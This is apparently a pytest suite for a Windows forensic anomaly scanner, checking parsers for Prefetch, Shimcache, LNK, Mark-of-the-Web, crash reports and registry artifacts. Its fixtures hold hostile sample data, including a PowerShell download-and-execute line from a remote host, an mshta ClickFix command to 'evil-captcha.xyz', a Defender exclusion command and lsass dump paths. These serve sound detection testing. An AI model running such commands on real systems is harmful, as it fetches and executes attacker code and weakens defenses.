import codecs
import json
import struct
import sys
from pathlib import Path

from fastapi.testclient import TestClient

PROJECT_ROOT = Path(__file__).resolve().parent.parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from backend.main import app  # noqa: E402
from backend.modules import anomaly_scan, deep_artifacts  # noqa: E402
from backend.schemas import AnomalyScanResponse  # noqa: E402

client = TestClient(app)

# 2026-11-25T12:00:00Z in Windows FILETIME
SAMPLE_FILETIME = 134085456000000000


def _build_scca_v30(exe_name: str, pf_hash: int, run_count: int, last_run_ft: int) -> bytes:
    buf = bytearray(256)
    struct.pack_into("<I", buf, 0, 30)
    buf[4:8] = b"SCCA"
    encoded = exe_name.encode("utf-16le")[:58]
    buf[16 : 16 + len(encoded)] = encoded
    struct.pack_into("<I", buf, 76, pf_hash)
    struct.pack_into("<Q", buf, 128, last_run_ft)
    struct.pack_into("<I", buf, 208, run_count)
    return bytes(buf)


def _build_shimcache_10ts(entries: list[tuple[str, int]]) -> bytes:
    out = bytearray(48)  # 48-byte Win10 header
    for path_str, ft in entries:
        path_bytes = path_str.encode("utf-16le")
        body = struct.pack("<H", len(path_bytes)) + path_bytes + struct.pack("<Q", ft) + struct.pack("<I", 0)
        block = b"10ts" + struct.pack("<II", 0, len(body)) + body
        out.extend(block)
    return bytes(out)


def _build_userassist_v5(run_count: int, last_run_ft: int) -> bytes:
    buf = bytearray(72)
    struct.pack_into("<I", buf, 4, run_count)
    struct.pack_into("<Q", buf, 60, last_run_ft)
    return bytes(buf)


def _build_recycle_i_v2(orig_path: str, orig_size: int, del_ft: int) -> bytes:
    path_bytes = (orig_path + "\x00").encode("utf-16le")
    char_len = len(orig_path) + 1
    return struct.pack("<QQQI", 2, orig_size, del_ft, char_len) + path_bytes


def test_01_prefetch_scca_parsing_and_offensive_flagging(tmp_path):
    pf_file = tmp_path / "MIMIKATZ.EXE-1234ABCD.pf"
    pf_file.write_bytes(_build_scca_v30("MIMIKATZ.EXE", 0x1234ABCD, 7, SAMPLE_FILETIME))

    clean_pf = tmp_path / "NOTEPAD.EXE-CAFEBABE.pf"
    clean_pf.write_bytes(_build_scca_v30("NOTEPAD.EXE", 0xCAFEBABE, 3, SAMPLE_FILETIME))

    res = deep_artifacts.parse_prefetch_artifacts(prefetch_dir=str(tmp_path))
    assert res["status"] == "ok"
    assert len(res["items"]) == 2
    by_name = {i["executable_name"]: i for i in res["items"]}
    assert by_name["MIMIKATZ.EXE"]["run_count"] == 7
    assert by_name["MIMIKATZ.EXE"]["prefetch_hash"] == "1234ABCD"
    assert by_name["MIMIKATZ.EXE"]["is_suspicious"] is True
    assert by_name["NOTEPAD.EXE"]["is_suspicious"] is False
    assert len(res["findings"]) == 1
    assert "T1003.001" in res["findings"][0].mitre_techniques


def test_02_shimcache_10ts_deleted_staging_binary():
    blob = _build_shimcache_10ts(
        [
            (r"\??\C:\Users\Public\stage_dropper.exe", SAMPLE_FILETIME),
            (r"\??\C:\Windows\System32\notepad.exe", SAMPLE_FILETIME),
        ]
    )
    res = deep_artifacts.parse_shimcache_artifacts(
        raw_bytes=blob,
        path_exists_fn=lambda p: "notepad.exe" in p.lower(),
    )
    assert res["status"] == "ok"
    assert len(res["items"]) == 2
    susp = [i for i in res["items"] if i["is_suspicious"]]
    assert len(susp) == 1
    assert susp[0]["exists_on_disk"] is False
    assert len(res["findings"]) == 1
    assert "T1070.004" in res["findings"][0].mitre_techniques


def test_03_userassist_rot13_decoding():
    raw_path = r"C:\Users\Public\rclone.exe"
    rot13_name = codecs.encode(raw_path, "rot_13")
    blob = _build_userassist_v5(run_count=12, last_run_ft=SAMPLE_FILETIME)

    res = deep_artifacts.parse_userassist_artifacts(entries=[(rot13_name, blob)])
    assert res["status"] == "ok"
    assert len(res["items"]) == 1
    assert res["items"][0]["target"] == raw_path
    assert res["items"][0]["run_count"] == 12
    assert res["items"][0]["is_suspicious"] is True
    assert len(res["findings"]) == 1


def test_04_recent_lnk_unc_admin_share(tmp_path):
    lnk = tmp_path / "dc01_share.lnk"
    lnk.write_bytes(b"\x4c\x00\x00\x00" + r"\\10.0.0.5\C$\Windows\Temp\loot.zip".encode("utf-16le") + b"\x00\x00")

    res = deep_artifacts.parse_recent_lnk_artifacts(recent_dir=str(tmp_path))
    assert res["status"] == "ok"
    assert len(res["items"]) == 1
    assert res["items"][0]["is_suspicious"] is True
    assert len(res["findings"]) == 1
    assert "T1021.002" in res["findings"][0].mitre_techniques


def test_05_runmru_clickfix_and_typed_paths():
    res = deep_artifacts.parse_runmru_and_typed_paths(
        runmru_values={
            "a": r"mshta https://evil-captcha.xyz/verify.hta\1",
            "b": r"notepad\1",
            "MRUList": "ab",
        },
        typed_paths_values={"url1": r"\\192.168.1.10\ADMIN$"},
    )
    assert res["status"] == "ok"
    assert len(res["findings"]) == 2
    assert all(f.severity == "High" for f in res["findings"])
    assert "T1204.002" in res["findings"][0].mitre_techniques


def test_06_psreadline_history(tmp_path):
    hist = tmp_path / "ConsoleHost_history.txt"
    hist.write_text(
        "Get-Date\n"
        "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://10.1.2.3/a.ps1')\n"
        "Add-MpPreference -ExclusionPath C:\\Users\\Public\n",
        encoding="utf-8",
    )
    res = deep_artifacts.parse_psreadline_history(history_path=str(hist))
    assert res["status"] == "ok"
    assert len(res["findings"]) == 2
    assert all("T1059.001" in f.mitre_techniques for f in res["findings"])


def test_07_pca_and_muicache_deleted_binary():
    res = deep_artifacts.parse_pca_and_muicache(
        pca_entries=[r"C:\Users\Alice\Downloads\payload.exe"],
        muicache_entries=[r"C:\Windows\Temp\procdump64.exe"],
        path_exists_fn=lambda _p: False,
    )
    assert res["status"] == "ok"
    assert len(res["findings"]) == 2
    assert all("T1070.004" in f.mitre_techniques for f in res["findings"])


def test_08_outbound_rdp_and_mountpoints2():
    res = deep_artifacts.parse_lateral_movement_artifacts(
        rdp_default={"MRU0": "10.10.20.5"},
        rdp_servers={"10.10.20.5": "CORP\\Admin"},
        mountpoints2=["##10.10.20.5#C$", "##fileserver#SharedDocs"],
    )
    assert res["status"] == "ok"
    assert len(res["findings"]) == 1
    assert "T1021.002" in res["findings"][0].mitre_techniques
    assert r"\\10.10.20.5\C$" in res["findings"][0].evidence


def test_09_motw_zone_identifier(tmp_path):
    drop = tmp_path / "invoice.hta"
    drop.write_text("<script>alert(1)</script>", encoding="utf-8")

    ads_map = {
        str(drop): "[ZoneTransfer]\nZoneId=3\nHostUrl=http://198.51.100.77/invoice.hta\nReferrerUrl=https://mail.example.com\n"
    }
    res = deep_artifacts.parse_motw_downloads(
        scan_dirs=[str(tmp_path)],
        read_ads_fn=lambda p: ads_map.get(p),
    )
    assert res["status"] == "ok"
    assert len(res["items"]) == 1
    assert res["items"][0]["is_suspicious"] is True
    assert len(res["findings"]) == 1
    assert res["findings"][0].severity == "High"
    assert "T1105" in res["findings"][0].mitre_techniques


def test_10_defender_exclusions_tampering():
    res = deep_artifacts.check_defender_exclusions(
        exclusions={
            "paths": [r"C:\Users\Public", r"C:\Program Files\LegitApp"],
            "processes": ["powershell.exe"],
            "extensions": [".ps1"],
        }
    )
    assert res["status"] == "ok"
    assert len(res["findings"]) == 3
    assert all(f.severity == "High" and "T1562.001" in f.mitre_techniques for f in res["findings"])


def test_11_jumplist_artifacts(tmp_path):
    jl = tmp_path / "f01b4d95cf55d32a.automaticDestinations-ms"
    jl.write_bytes(b"\xd0\xcf\x11\xe0" + r"\\10.0.0.9\ADMIN$\evil.exe".encode("utf-16le") + b"\x00\x00")

    res = deep_artifacts.parse_jumplist_artifacts(jumplist_dirs=[str(tmp_path)])
    assert res["status"] == "ok"
    assert len(res["findings"]) == 1
    assert "T1021.002" in res["findings"][0].mitre_techniques


def test_12_recycle_bin_i_header(tmp_path):
    sid_dir = tmp_path / "S-1-5-21-1001"
    sid_dir.mkdir()
    i_file = sid_dir / "$IABCD12.dmp"
    i_file.write_bytes(_build_recycle_i_v2(r"C:\Windows\Temp\lsass.dmp", 45000000, SAMPLE_FILETIME))

    res = deep_artifacts.parse_recycle_bin_artifacts(recycle_root=str(tmp_path))
    assert res["status"] == "ok"
    assert len(res["items"]) == 1
    assert res["items"][0]["original_path"] == r"C:\Windows\Temp\lsass.dmp"
    assert len(res["findings"]) == 1
    assert "T1070.004" in res["findings"][0].mitre_techniques


def test_13_firewall_rules_tampering():
    res = deep_artifacts.check_firewall_rules(
        rules={
            "rule1": r"v2.31|Action=Allow|Active=TRUE|Dir=In|LPort=4444|App=C:\Users\Public\beacon.exe|Name=AllowBeacon|",
            "rule2": r"v2.31|Action=Allow|Active=TRUE|Dir=Out|App=C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe|Name=AllowPS|",
            "rule3": r"v2.31|Action=Block|Active=TRUE|Dir=In|App=C:\Users\Public\blocked.exe|Name=Blocked|",
        }
    )
    assert res["status"] == "ok"
    assert len(res["findings"]) == 2
    assert all("T1562.004" in f.mitre_techniques for f in res["findings"])


def test_14_wer_crash_reports(tmp_path):
    rep_dir = tmp_path / "AppCrash_evil_1234"
    rep_dir.mkdir()
    (rep_dir / "Report.wer").write_text(
        f"AppPath=C:\\Users\\Public\\implant.exe\nOriginalFileName=implant.exe\nEventTime={SAMPLE_FILETIME}\n",
        encoding="utf-16le",
    )

    res = deep_artifacts.parse_wer_crash_reports(
        wer_dirs=[str(tmp_path)],
        path_exists_fn=lambda _p: False,
    )
    assert res["status"] == "ok"
    assert len(res["findings"]) == 1
    assert res["findings"][0].severity == "High"
    assert "T1070.004" in res["findings"][0].mitre_techniques


def test_15_usbstor_artifacts():
    res = deep_artifacts.parse_usbstor_artifacts(
        usbstor_entries=[
            {
                "device_class": "Disk&Ven_SanDisk&Prod_Ultra",
                "serial_number": "4C53000123456&0",
                "friendly_name": "SanDisk Ultra USB Device",
                "last_write_time": "2026-11-25T12:00:00Z",
                "is_suspicious": False,
                "risk_reason": "",
            }
        ]
    )
    assert res["status"] == "ok"
    assert len(res["items"]) == 1
    assert res["findings"] == []


def test_16_proxy_pac_hijack():
    res = deep_artifacts.check_proxy_hijack(
        settings=[
            {
                "hive": "HKCU",
                "proxy_enable": 1,
                "proxy_server": "127.0.0.1:8080",
                "auto_config_url": "http://evil-proxy.xyz/wpad.dat",
            }
        ]
    )
    assert res["status"] == "ok"
    assert len(res["findings"]) == 2
    assert all("T1090" in f.mitre_techniques for f in res["findings"])


def test_17_hosts_file_tampering(monkeypatch):
    from unittest.mock import mock_open

    fake_hosts_path = r"C:\Windows\System32\drivers\etc\hosts"
    fake_hosts_content = (
        "# comment\n"
        "127.0.0.1 localhost\n"
        "0.0.0.0 www.virustotal.com\n"
        "127.0.0.1 windowsupdate.microsoft.com\n"
    )
    monkeypatch.setattr(deep_artifacts.os.path, "isfile", lambda p: p == fake_hosts_path)
    monkeypatch.setattr("builtins.open", mock_open(read_data=fake_hosts_content))
    res = deep_artifacts.check_hosts_file_tampering(hosts_path=fake_hosts_path)
    assert res["status"] == "ok"
    assert len(res["findings"]) == 2
    assert all(f.severity == "High" and "T1565.001" in f.mitre_techniques for f in res["findings"])


def test_18_rdp_bitmap_cache(tmp_path):
    (tmp_path / "bcache24.bmc").write_bytes(b"\x00" * 4096)
    (tmp_path / "Cache0001.bin").write_bytes(b"\x00" * 2048)

    res = deep_artifacts.parse_rdp_bitmap_cache(cache_dir=str(tmp_path))
    assert res["status"] == "ok"
    assert res["file_count"] == 2
    assert res["total_size_bytes"] == 6144
    assert res["latest_modified"] != ""


def test_19_shell_mru_and_wordwheelquery():
    res = deep_artifacts.parse_shell_mru_artifacts(
        opensave_entries=["[zip] loot.zip"],
        lastvisited_entries=["notepad.exe | C:\\Users\\Public"],
        wordwheel_terms=["company_passwords.xlsx", "holiday photos"],
    )
    assert res["status"] == "ok"
    assert len(res["findings"]) == 1
    assert "T1083" in res["findings"][0].mitre_techniques


def test_20_env_and_path_hijacking():
    res = deep_artifacts.check_env_and_path_hijacking(
        hkcu_env={"COR_PROFILER": "{11111111-2222-3333-4444-555555555555}", "COR_ENABLE_PROFILING": "1"},
        hklm_env={"Path": r"C:\Users\Public\bin;C:\Windows\System32;C:\Windows"},
    )
    assert res["status"] == "ok"
    assert len(res["findings"]) == 3
    mitres = {m for f in res["findings"] for m in f.mitre_techniques}
    assert "T1574.007" in mitres
    assert "T1574.012" in mitres


def test_mask_windows_usernames_in_deep_artifacts():
    sample = {
        "path": r"C:\Users\SecretAnalyst\Downloads\tool.exe",
        "public": r"C:\Users\Public\keepme.exe",
    }
    masked = deep_artifacts.mask_windows_usernames(sample)
    assert "SecretAnalyst" not in masked["path"]
    assert r"C:\Users\<REDACTED>\Downloads\tool.exe" == masked["path"]
    assert r"C:\Users\Public\keepme.exe" == masked["public"]


def test_anomaly_scan_sse_stream_endpoint(monkeypatch):
    def fake_run_anomaly_scan(include_memory_scan=False, progress_callback=None):
        if progress_callback:
            progress_callback(10, "processes", "Processes checked")
            progress_callback(55, "deep_prefetch", "Prefetch checked")
            progress_callback(100, "complete", "Done")
        return AnomalyScanResponse(
            scan_duration_seconds=0.12,
            total_processes_inspected=42,
            high_risk_count=0,
            medium_risk_count=0,
            low_risk_count=0,
            findings=[],
            persistence_entries=[],
            execution_artifacts=[],
        )

    monkeypatch.setattr("backend.main.run_anomaly_scan", fake_run_anomaly_scan)

    with client.stream("GET", "/api/v1/anomaly-scan/stream?include_memory_scan=false") as resp:
        assert resp.status_code == 200
        assert "text/event-stream" in resp.headers.get("content-type", "")
        raw_text = "".join(resp.iter_text())

    events = []
    cur_event = None
    for line in raw_text.splitlines():
        if line.startswith("event: "):
            cur_event = line[len("event: ") :].strip()
        elif line.startswith("data: ") and cur_event:
            events.append((cur_event, json.loads(line[len("data: ") :])))
            cur_event = None

    progress_events = [d for name, d in events if name == "progress"]
    complete_events = [d for name, d in events if name == "complete"]

    assert len(progress_events) == 3
    assert progress_events[0]["percent"] == 10
    assert progress_events[-1]["percent"] == 100
    assert len(complete_events) == 1
    parsed = AnomalyScanResponse.model_validate(complete_events[0])
    assert parsed.total_processes_inspected == 42


def test_fp_tuning_01_motw_excludes_loopback_keeps_external_raw_ip(tmp_path):
    local_zip = tmp_path / "dfir-evidence-2026.zip"
    local_zip.write_bytes(b"PK\x03\x04")
    zero_zip = tmp_path / "local_zero.zip"
    zero_zip.write_bytes(b"PK\x03\x04")
    ext_exe = tmp_path / "payload.exe"
    ext_exe.write_bytes(b"MZ")

    ads_map = {
        str(local_zip): "[ZoneTransfer]\nZoneId=3\nHostUrl=http://127.0.0.1:8000/api/v1/export\nReferrerUrl=http://localhost:8000/\n",
        str(zero_zip): "[ZoneTransfer]\nZoneId=3\nHostUrl=http://0.0.0.0:8000/local_zero.zip\nReferrerUrl=http://[::1]:8000/\n",
        str(ext_exe): "[ZoneTransfer]\nZoneId=3\nHostUrl=http://185.220.101.5/payload.exe\n",
    }
    res = deep_artifacts.parse_motw_downloads(
        scan_dirs=[str(tmp_path)],
        read_ads_fn=lambda p: ads_map.get(p),
    )
    assert res["status"] == "ok"
    assert len(res["findings"]) == 1
    assert res["findings"][0].severity == "High"
    assert "payload.exe" in res["findings"][0].process_name
    assert "185.220.101.5" in res["findings"][0].evidence


def test_fp_tuning_02_system32_lolbins_suppressed_vs_staging_and_offensive(tmp_path):
    # Shimcache: System32/SysWOW64 certutil/bitsadmin -> 0 High alerts (still in items);
    # Users\Public\certutil.exe and mimikatz.exe -> High alerts.
    blob = _build_shimcache_10ts(
        [
            (r"\??\C:\Windows\System32\certutil.exe", SAMPLE_FILETIME),
            (r"\??\C:\Windows\SysWOW64\bitsadmin.exe", SAMPLE_FILETIME),
            (r"\??\C:\Users\Public\certutil.exe", SAMPLE_FILETIME),
            (r"\??\C:\Tools\mimikatz.exe", SAMPLE_FILETIME),
        ]
    )
    shim = deep_artifacts.parse_shimcache_artifacts(
        raw_bytes=blob,
        path_exists_fn=lambda _p: True,
    )
    assert shim["status"] == "ok"
    assert len(shim["items"]) == 4
    by_path = {i["path"]: i for i in shim["items"]}
    assert by_path[r"C:\Windows\System32\certutil.exe"]["is_suspicious"] is False
    assert by_path[r"C:\Windows\SysWOW64\bitsadmin.exe"]["is_suspicious"] is False
    assert by_path[r"C:\Users\Public\certutil.exe"]["is_suspicious"] is True
    assert by_path[r"C:\Tools\mimikatz.exe"]["is_suspicious"] is True
    assert len(shim["findings"]) == 2
    assert all(f.severity == "High" for f in shim["findings"])
    flagged_evidences = " | ".join(f.evidence for f in shim["findings"])
    assert r"C:\Users\Public\certutil.exe" in flagged_evidences
    assert r"C:\Tools\mimikatz.exe" in flagged_evidences

    # Prefetch: built-in CERTUTIL.EXE -> 0 High alerts (still in items); MIMIKATZ.EXE -> High alert.
    (tmp_path / "CERTUTIL.EXE-11223344.pf").write_bytes(_build_scca_v30("CERTUTIL.EXE", 0x11223344, 2, SAMPLE_FILETIME))
    (tmp_path / "MIMIKATZ.EXE-AABBCCDD.pf").write_bytes(_build_scca_v30("MIMIKATZ.EXE", 0xAABBCCDD, 1, SAMPLE_FILETIME))
    pf = deep_artifacts.parse_prefetch_artifacts(prefetch_dir=str(tmp_path))
    assert len(pf["items"]) == 2
    assert len(pf["findings"]) == 1
    assert pf["findings"][0].process_name == "MIMIKATZ.EXE"

    # PCA/MUICache: System32 vssadmin -> 0 alerts; staging vssadmin -> High alert.
    pca = deep_artifacts.parse_pca_and_muicache(
        pca_entries=[r"C:\Windows\System32\vssadmin.exe", r"C:\Users\Public\vssadmin.exe"],
        muicache_entries=[],
        path_exists_fn=lambda _p: True,
    )
    assert len(pca["findings"]) == 1
    assert pca["findings"][0].severity == "High"
    assert r"C:\Users\Public\vssadmin.exe" in pca["findings"][0].evidence


def test_fp_tuning_03_trusted_programdata_wer_and_recent_lnk_archives(tmp_path):
    # WER: Trusted ProgramData\Microsoft\Windows Defender -> 0 staging alerts
    wer_root = tmp_path / "wer"
    rep_def = wer_root / "AppCrash_MsMpEng_1"
    rep_def.mkdir(parents=True)
    (rep_def / "Report.wer").write_text(
        f"AppPath=C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\MsMpEng.exe\n"
        f"OriginalFileName=MsMpEng.exe\nEventTime={SAMPLE_FILETIME}\n",
        encoding="utf-16le",
    )
    rep_evil = wer_root / "AppCrash_Evil_2"
    rep_evil.mkdir(parents=True)
    (rep_evil / "Report.wer").write_text(
        f"AppPath=C:\\ProgramData\\evil_stage\\dropper.exe\n"
        f"OriginalFileName=dropper.exe\nEventTime={SAMPLE_FILETIME}\n",
        encoding="utf-16le",
    )
    wer_res = deep_artifacts.parse_wer_crash_reports(
        wer_dirs=[str(wer_root)],
        path_exists_fn=lambda _p: True,
    )
    assert wer_res["status"] == "ok"
    assert len(wer_res["findings"]) == 1
    assert "dropper.exe" in wer_res["findings"][0].evidence
    assert not any("MsMpEng.exe" in f.evidence for f in wer_res["findings"])

    # Recent LNK: benign Downloads .zip suppressed; suspicious Downloads dump .zip and Public .zip still flagged
    lnk_root = tmp_path / "recent"
    lnk_root.mkdir()
    (lnk_root / "benign.lnk").write_bytes(
        b"\x4c\x00\x00\x00" + r"C:\Users\alice\Downloads\dfir-evidence-2026.zip".encode("utf-16le") + b"\x00\x00"
    )
    (lnk_root / "susp_dump.lnk").write_bytes(
        b"\x4c\x00\x00\x00" + r"C:\Users\alice\Downloads\lsass_dump.zip".encode("utf-16le") + b"\x00\x00"
    )
    (lnk_root / "public_archive.lnk").write_bytes(
        b"\x4c\x00\x00\x00" + r"C:\Users\Public\bundle.7z".encode("utf-16le") + b"\x00\x00"
    )
    lnk_res = deep_artifacts.parse_recent_lnk_artifacts(recent_dir=str(lnk_root))
    assert lnk_res["status"] == "ok"
    assert len(lnk_res["findings"]) == 2
    evidences = " | ".join(f.evidence for f in lnk_res["findings"])
    assert "dfir-evidence-2026.zip" not in evidences
    assert "lsass_dump.zip" in evidences
    assert "bundle.7z" in evidences


def test_fp_calibration_wer_servicing_motw_nul_and_turkish_unicode(tmp_path):
    # 1. WER Crash Reports: Edge/EdgeWebView/WinSxS deleted binaries recorded in items, NOT escalated
    wer_root = tmp_path / "wer_servicing"
    for folder, app_path, fname in (
        ("Crash_Edge", r"C:\Program Files (x86)\Microsoft\Edge\Application\130.0\msedge.exe", "msedge.exe"),
        ("Crash_WebView", r"C:\Program Files (x86)\Microsoft\EdgeWebView\Application\130.0\msedgewebview2.exe", "msedgewebview2.exe"),
        ("Crash_WinSxS", r"C:\Windows\WinSxS\amd64_pkg\helper.exe", "helper.exe"),
        ("Crash_Custom", r"C:\Tools\crashed_tool.exe", "crashed_tool.exe"),
    ):
        d = wer_root / folder
        d.mkdir(parents=True)
        (d / "Report.wer").write_text(
            f"AppPath={app_path}\nOriginalFileName={fname}\nEventTime={SAMPLE_FILETIME}\n",
            encoding="utf-16le",
        )

    wer_res = deep_artifacts.parse_wer_crash_reports(
        wer_dirs=[str(wer_root)],
        path_exists_fn=lambda _p: False,
    )
    assert wer_res["status"] == "ok"
    assert len(wer_res["items"]) == 4  # All 4 still recorded for execution_artifacts
    assert len(wer_res["findings"]) == 1  # Only non-servicing deleted binary escalated
    assert wer_res["findings"][0].severity == "Medium"
    assert "crashed_tool.exe" in wer_res["findings"][0].evidence
    assert "T1070.004" in wer_res["findings"][0].mitre_techniques

    # 2. Zone.Identifier NUL-byte stripping
    dl_dir = tmp_path / "dl"
    dl_dir.mkdir()
    sample_exe = dl_dir / "setup.exe"
    sample_exe.write_bytes(b"MZ")
    motw_res = deep_artifacts.parse_motw_downloads(
        scan_dirs=[str(dl_dir)],
        read_ads_fn=lambda _p: "[ZoneTransfer]\r\nZoneId=3\x00\r\nHostUrl=https://downloads.example.com/setup.exe\x00\r\nReferrerUrl=https://example.com/\x00\r\n",
    )
    assert motw_res["status"] == "ok"
    assert len(motw_res["items"]) == 1
    assert motw_res["items"][0]["zone_id"] == "3"
    assert motw_res["items"][0]["host_url"] == "https://downloads.example.com/setup.exe"
    assert motw_res["items"][0]["referrer_url"] == "https://example.com/"
    assert "\x00" not in motw_res["items"][0]["host_url"]
    assert "\x00" not in motw_res["items"][0]["referrer_url"]

    # 3. Turkish / Unicode path preservation in Recent LNK & JumpList
    turkish_lnk_path = r"C:\Users\Hakan\Masaüstü\Şirket_İç_Rapor_ÖĞÜÇ_ığş.docx"
    lnk_dir = tmp_path / "lnk_tr"
    lnk_dir.mkdir()
    # Include both truncated ANSI fallback and full UTF-16LE path to verify UTF-16LE wins
    (lnk_dir / "rapor.lnk").write_bytes(
        b"\x4c\x00\x00\x00"
        + b"C:\\Users\\Hakan\\Masa\xfcst\xfc\\fallback.docx\x00"
        + turkish_lnk_path.encode("utf-16le")
        + b"\x00\x00"
    )
    lnk_res = deep_artifacts.parse_recent_lnk_artifacts(recent_dir=str(lnk_dir))
    assert lnk_res["status"] == "ok"
    assert lnk_res["items"][0]["target"] == turkish_lnk_path

    turkish_jl_path = r"D:\Belgeler\İnsan_Kaynakları\Çalışan_Özlük_Ücret_Ğş.xlsx"
    jl_dir = tmp_path / "jl_tr"
    jl_dir.mkdir()
    (jl_dir / "app1.automaticDestinations-ms").write_bytes(
        b"\x00\x00" + turkish_jl_path.encode("utf-16le") + b"\x00\x00"
    )
    jl_res = deep_artifacts.parse_jumplist_artifacts(jumplist_dirs=[str(jl_dir)])
    assert jl_res["status"] == "ok"
    assert any(it["target"] == turkish_jl_path for it in jl_res["items"])


def _build_ms_shllink(
    local_base_ansi: str = "",
    local_base_unicode: str = "",
    working_dir: str = "",
    append_tracker_block: bool = True,
) -> bytes:
    """Build a realistic MS-SHLLINK (.lnk) binary with LinkInfo, StringData, and TrackerDataBlock."""
    clsid = b"\x01\x14\x02\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00\x46"
    flags = 0x80  # IsUnicode
    if local_base_ansi or local_base_unicode:
        flags |= 0x02  # HasLinkInfo
    if working_dir:
        flags |= 0x10  # HasWorkingDir

    header = bytearray(76)
    struct.pack_into("<I", header, 0, 0x4C)
    header[4:20] = clsid
    struct.pack_into("<I", header, 20, flags)

    body = bytearray()

    if flags & 0x02:
        vol_id = struct.pack("<IIII", 16, 3, 0x12345678, 16)
        ansi_bytes = (local_base_ansi.encode("cp1252", errors="replace") + b"\x00") if local_base_ansi else b"\x00"
        suffix_ansi = b"\x00"
        if local_base_unicode:
            li_hdr_size = 0x24
            vol_off = li_hdr_size
            local_off = vol_off + len(vol_id)
            suffix_off = local_off + len(ansi_bytes)
            local_u_off = suffix_off + len(suffix_ansi)
            u_bytes = local_base_unicode.encode("utf-16le") + b"\x00\x00"
            suffix_u_off = local_u_off + len(u_bytes)
            suffix_u = b"\x00\x00"
            li_payload = vol_id + ansi_bytes + suffix_ansi + u_bytes + suffix_u
            li_size = li_hdr_size + len(li_payload)
            li_hdr = struct.pack(
                "<IIIIIIIII",
                li_size,
                li_hdr_size,
                0x01,  # VolumeIDAndLocalBasePath
                vol_off,
                local_off,
                0,
                suffix_off,
                local_u_off,
                suffix_u_off,
            )
            body.extend(li_hdr + li_payload)
        else:
            li_hdr_size = 0x1C
            vol_off = li_hdr_size
            local_off = vol_off + len(vol_id)
            suffix_off = local_off + len(ansi_bytes)
            li_payload = vol_id + ansi_bytes + suffix_ansi
            li_size = li_hdr_size + len(li_payload)
            li_hdr = struct.pack(
                "<IIIIIII",
                li_size,
                li_hdr_size,
                0x01,
                vol_off,
                local_off,
                0,
                suffix_off,
            )
            body.extend(li_hdr + li_payload)

    if working_dir:
        w_bytes = working_dir.encode("utf-16le")
        body.extend(struct.pack("<H", len(working_dir)) + w_bytes)

    if append_tracker_block:
        # TrackerDataBlock starts with BlockSize = 0x60 (bytes: 60 00 00 00 -> UTF-16LE '`')
        tracker = bytearray(0x60)
        struct.pack_into("<II", tracker, 0, 0x60, 0xA0000003)
        body.extend(tracker)
    body.extend(struct.pack("<I", 0))  # TerminalBlock
    return bytes(header) + bytes(body)


def test_recent_lnk_ms_shllink_full_path_no_trailing_backtick_and_turkish_unicode(tmp_path):
    # Case 1: ANSI-only LinkInfo + UTF-16LE WorkingDir followed immediately by TrackerDataBlock (0x60 0x00 = '`')
    # Previously this truncated to "C:\\Users\\analyst\\Downloads\\`"
    ansi_target = r"C:\Users\analyst\Downloads\Quarterly Report 2026.pdf"
    (tmp_path / "Quarterly Report 2026.pdf.lnk").write_bytes(
        _build_ms_shllink(
            local_base_ansi=ansi_target,
            working_dir=r"C:\Users\analyst\Downloads\\",
            append_tracker_block=True,
        )
    )

    # Case 2: Unicode LinkInfo with Turkish characters and spaces + TrackerDataBlock
    tr_target = r"C:\AIAnalyst\graylog\Şirket Güvenlik Raporu İıŞşĞğÜüÖöÇç.docx"
    (tmp_path / "tr_report.lnk").write_bytes(
        _build_ms_shllink(
            local_base_ansi=r"C:\AIAnalyst\graylog\fallback.docx",
            local_base_unicode=tr_target,
            working_dir=r"C:\AIAnalyst\graylog\\",
            append_tracker_block=True,
        )
    )

    res = deep_artifacts.parse_recent_lnk_artifacts(recent_dir=str(tmp_path))
    assert res["status"] == "ok"
    by_name = {it["lnk_name"]: it["target"] for it in res["items"]}

    assert by_name["Quarterly Report 2026.pdf.lnk"] == ansi_target
    assert "`" not in by_name["Quarterly Report 2026.pdf.lnk"]
    assert by_name["tr_report.lnk"] == tr_target
    assert "`" not in by_name["tr_report.lnk"]


def test_motw_zone_identifier_strips_nul_bytes_from_urls_and_evidence(tmp_path):
    sample = tmp_path / "installer.hta"
    sample.write_text("<html></html>", encoding="utf-8")

    res = deep_artifacts.parse_motw_downloads(
        scan_dirs=[str(tmp_path)],
        read_ads_fn=lambda _p: (
            "[ZoneTransfer]\r\n"
            "ZoneId=3\x00\r\n"
            "HostUrl=http://198.51.100.42/installer.hta\x00\r\n"
            "ReferrerUrl=https://portal.example.org/files\x00\r\n"
        ),
    )
    assert res["status"] == "ok"
    assert len(res["items"]) == 1
    item = res["items"][0]
    assert item["host_url"] == "http://198.51.100.42/installer.hta"
    assert item["referrer_url"] == "https://portal.example.org/files"
    assert "\x00" not in item["host_url"]
    assert "\x00" not in item["referrer_url"]
    assert len(res["findings"]) == 1
    assert "\x00" not in res["findings"][0].evidence
